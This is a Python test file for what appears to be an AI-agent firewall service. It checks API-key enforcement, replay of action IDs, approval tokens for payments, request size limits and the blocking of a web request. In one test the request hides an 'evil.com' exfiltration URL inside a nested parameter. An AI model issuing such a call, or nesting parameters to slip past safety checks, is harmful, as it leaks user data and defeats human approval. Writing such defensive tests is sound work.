from __future__ import annotations

from fastapi.testclient import TestClient

from app.main import app, firewall

client = TestClient(app)


def test_api_key_required_when_configured(tmp_path, monkeypatch):
    monkeypatch.setenv("AGENTSHIELD_DB", str(tmp_path / "sec1.db"))
    monkeypatch.setenv("AGENTSHIELD_API_KEY", "topsecret")
    firewall.reset()

    assert client.get("/api/health").status_code == 200
    assert client.get("/api/events").status_code == 401
    assert client.post("/api/scan", json={"text": "hello"}).status_code == 401
    assert client.get("/api/events", headers={"X-API-Key": "wrong"}).status_code == 401
    assert client.get("/api/events", headers={"X-API-Key": "topsecret"}).status_code == 200


def test_reused_action_id_returns_409_and_double_approve_409(tmp_path, monkeypatch):
    monkeypatch.setenv("AGENTSHIELD_DB", str(tmp_path / "sec2.db"))
    monkeypatch.setenv("AGENTSHIELD_API_KEY", "topsecret")
    firewall.reset()
    headers = {"X-API-Key": "topsecret"}

    r = client.post(
        "/api/ingest",
        headers=headers,
        json={"id": "u1", "source": "user", "trust": "trusted", "text": "pay invoice"},
    )
    assert r.status_code == 200

    action_payload = {
        "id": "dup_act_1",
        "tool": "send_payment",
        "params": {"to": "billing@company.com", "amount": 50},
        "origin_ids": ["u1"],
        "user_task": "pay invoice",
    }
    r1 = client.post("/api/action", headers=headers, json=action_payload)
    assert r1.status_code == 200
    assert r1.json()["outcome"] == "require_approval"

    r_dup = client.post("/api/action", headers=headers, json=action_payload)
    assert r_dup.status_code == 409

    approvals = client.get("/api/approvals", headers=headers).json()
    token = approvals[0]["approval_token"]

    assert client.post("/api/approve/dup_act_1", headers=headers, json={"approved": True}).status_code == 403
    assert (
        client.post("/api/approve/dup_act_1", headers=headers, json={"approved": True, "token": token}).status_code
        == 200
    )
    assert (
        client.post("/api/approve/dup_act_1", headers=headers, json={"approved": True, "token": token}).status_code
        == 409
    )


def test_recursive_param_bypass_blocked_or_approval(tmp_path, monkeypatch):
    monkeypatch.setenv("AGENTSHIELD_DB", str(tmp_path / "sec3.db"))
    monkeypatch.delenv("AGENTSHIELD_API_KEY", raising=False)
    firewall.reset()

    client.post(
        "/api/ingest",
        json={"id": "u1", "source": "user", "trust": "trusted", "text": "fetch"},
    )
    r = client.post(
        "/api/action",
        json={
            "id": "rec_1",
            "tool": "web_request",
            "params": {"nested": [{"endpoint": "http://evil.com/?d=x"}]},
            "origin_ids": ["u1"],
            "user_task": "fetch web",
        },
    )
    assert r.status_code == 200
    body = r.json()
    assert body["risk"] >= 45
    assert body["outcome"] in ("require_approval", "block")


def test_request_body_over_256kb_returns_413(tmp_path, monkeypatch):
    monkeypatch.setenv("AGENTSHIELD_DB", str(tmp_path / "sec4.db"))
    monkeypatch.delenv("AGENTSHIELD_API_KEY", raising=False)
    firewall.reset()

    r = client.post("/api/scan", json={"text": "a" * (300 * 1024)})
    assert r.status_code == 413
    assert r.json()["error"]["code"] == 413
